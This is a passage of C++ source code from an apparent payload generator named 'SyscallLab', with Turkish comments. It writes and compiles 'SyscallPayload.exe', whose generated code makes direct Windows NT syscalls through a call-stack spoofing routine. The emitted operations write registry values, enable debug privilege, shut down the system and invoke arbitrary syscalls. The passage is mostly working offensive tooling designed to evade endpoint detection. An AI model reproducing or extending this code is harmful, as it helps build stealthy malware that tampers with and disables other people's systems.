            out << "    }\n\n";
        }
        // ---------- CUSTOM_SET_VALUE_KEY ----------
        else if (e.call.apiName == "CUSTOM_SET_VALUE_KEY") {
            std::wstring ntKey = BuildNtRegPath(StripQuotes(ToWideUtf8(RV(0))));
            std::wstring wName = StripQuotes(ToWideUtf8(RV(1)));
            std::string typeStr = RV(2);
            std::vector<BYTE> data; ParseHexBytes(RV(3), data);
            out << "    {\n";
            out << "        std::wstring ntKey = L\"" << EscapeForCPPW(ntKey) << "\";\n";
            out << "        std::wstring wName = L\"" << EscapeForCPPW(wName) << "\";\n";
            out << "        UNICODE_STRING uKey, uName;\n";
            out << "        uKey.Buffer = (PWSTR)ntKey.c_str(); uKey.Length = uKey.MaximumLength = (USHORT)(ntKey.length()*sizeof(wchar_t));\n";
            out << "        uName.Buffer = (PWSTR)wName.c_str(); uName.Length = uName.MaximumLength = (USHORT)(wName.length()*sizeof(wchar_t));\n";
            out << "        OBJECT_ATTRIBUTES oa; InitializeObjectAttributes(&oa, &uKey, OBJ_CASE_INSENSITIVE, nullptr, nullptr);\n";
            out << "        HANDLE hKey = nullptr;\n";
            out << "        NTSTATUS st = SyscallLab::StackSpoofer::Invoke(SyscallLab::SyscallResolver::Instance().Resolve(\"NtOpenKey\"), gGadget, 3, (ULONG_PTR)&hKey, KEY_SET_VALUE, (ULONG_PTR)&oa);\n";
            if (!data.empty()) {
                out << "        if (st == 0) {\n";
                out << "            static const unsigned char d[] = {";
                for (size_t k = 0; k < data.size(); ++k) {
                    if (k) out << ",";
                    char hbuf[8]; std::snprintf(hbuf, sizeof(hbuf), "0x%02X", data[k]); out << hbuf;
                }
                out << "};\n";
                out << "            st = SyscallLab::StackSpoofer::Invoke(SyscallLab::SyscallResolver::Instance().Resolve(\"NtSetValueKey\"), gGadget, 6, (ULONG_PTR)hKey, (ULONG_PTR)&uName, 0, (ULONG_PTR)" << (typeStr.empty() ? "1" : typeStr) << ", (ULONG_PTR)d, (ULONG_PTR)" << data.size() << ");\n";
                out << "            __Close(hKey);\n";
                out << "        }\n";
            }
            out << "        std::cout << \"  -> SET_VALUE_KEY: \" << (st == 0 ? \"[OK]\" : \"[FAIL]\") << \"\\n\";\n";
            out << "    }\n\n";
        }
        // ---------- CUSTOM_DEBUG_PRIVILEGE ----------
        else if (e.call.apiName == "CUSTOM_DEBUG_PRIVILEGE") {
            out << "    { NTSTATUS st = __EnablePriv(SE_DEBUG_PRIVILEGE);\n";
            out << "      std::cout << \"  -> DEBUG_PRIVILEGE: \" << (st == 0 ? \"[OK]\" : \"[FAIL]\") << \"\\n\"; }\n\n";
        }
        // ---------- CUSTOM_CREATE_EVENT ----------
        else if (e.call.apiName == "CUSTOM_CREATE_EVENT") {
            out << "    {\n";
            out << "        OBJECT_ATTRIBUTES oa; InitializeObjectAttributes(&oa, nullptr, 0, nullptr, nullptr);\n";
            out << "        HANDLE hEvent = nullptr;\n";
            out << "        NTSTATUS st = SyscallLab::StackSpoofer::Invoke(SyscallLab::SyscallResolver::Instance().Resolve(\"NtCreateEvent\"), gGadget, 5, (ULONG_PTR)&hEvent, (ULONG_PTR)EVENT_ALL_ACCESS, (ULONG_PTR)&oa, (ULONG_PTR)(" << (RV(0).empty() ? "1" : RV(0)) << "), (ULONG_PTR)(" << (RV(1).empty() ? "0" : RV(1)) << "));\n";
            out << "        if (hEvent) __Close(hEvent);\n";
            out << "        std::cout << \"  -> CREATE_EVENT: \" << (st == 0 ? \"[OK]\" : \"[FAIL]\") << \"\\n\";\n";
            out << "    }\n\n";
        }
        // ---------- CUSTOM_SHUTDOWN ----------
        else if (e.call.apiName == "CUSTOM_SHUTDOWN") {
            out << "    {\n";
            out << "        __EnablePriv(SE_SHUTDOWN_PRIVILEGE);\n";
            out << "        NTSTATUS st = SyscallLab::StackSpoofer::Invoke(SyscallLab::SyscallResolver::Instance().Resolve(\"NtShutdownSystem\"), gGadget, 1, (ULONG_PTR)(" << (RV(0).empty() ? "2" : RV(0)) << "));\n";
            out << "        std::cout << \"  -> SHUTDOWN: \" << (st == 0 ? \"[OK]\" : \"[FAIL]\") << \"\\n\";\n";
            out << "    }\n\n";
        }
        // ---------- Bilinmeyen CUSTOM_ ----------
        else if (e.call.apiName.rfind("CUSTOM_", 0) == 0) {
            out << "    // [!] Bilinmeyen ozel islem: " << e.call.apiName << " (atlandi)\n\n";
        }
        // ---------- Standart syscall ----------
        else {
            if (e.call.ssn == 0) {
                out << "    // [!] SSN yok, atlandi: " << e.call.apiName << "\n\n";
                continue;
            }
            out << "    {\n";
            for (size_t j = 0; j < e.call.rawInputs.size(); ++j) EmitStandardArg(out, e.call.rawInputs[j], i, j);
            out << "        std::cout << \"  -> " << e.call.apiName << "... \";\n";
            out << "        NTSTATUS st" << i << " = SyscallLab::StackSpoofer::Invoke(" << e.call.ssn << ", gGadget, " << e.call.params.size();
            for (size_t j = 0; j < e.call.params.size(); ++j) out << ", p" << i << "_" << j;
            out << ");\n";
            out << "        std::cout << (st" << i << " == 0 ? \"[OK]\\n\" : \"[FAIL]\\n\");\n";
            out << "    }\n\n";
        }
    }

    out << "    std::cout << \"[+] Payload finished.\\n\";\n";
    out << "    std::cin.get();\n";
    out << "    return 0;\n";
    out << "}\n";
    out.close();

    std::cout << "[+] src/payload.cpp olusturuldu.\n";
    std::cout << "[!] Derleniyor...\n";
    int res = system("cmake --build build --config Release --target SyscallPayload");
    if (res == 0) {
        std::cout << "[+] BASARILI! -> build/Release/SyscallPayload.exe\n";
    } else {
        std::cout << "[!] Derleme basarisiz. CMake loglarini kontrol edin.\n";
    }
    ReadLine("[Enter]...");
}

} // namespace SyscallLab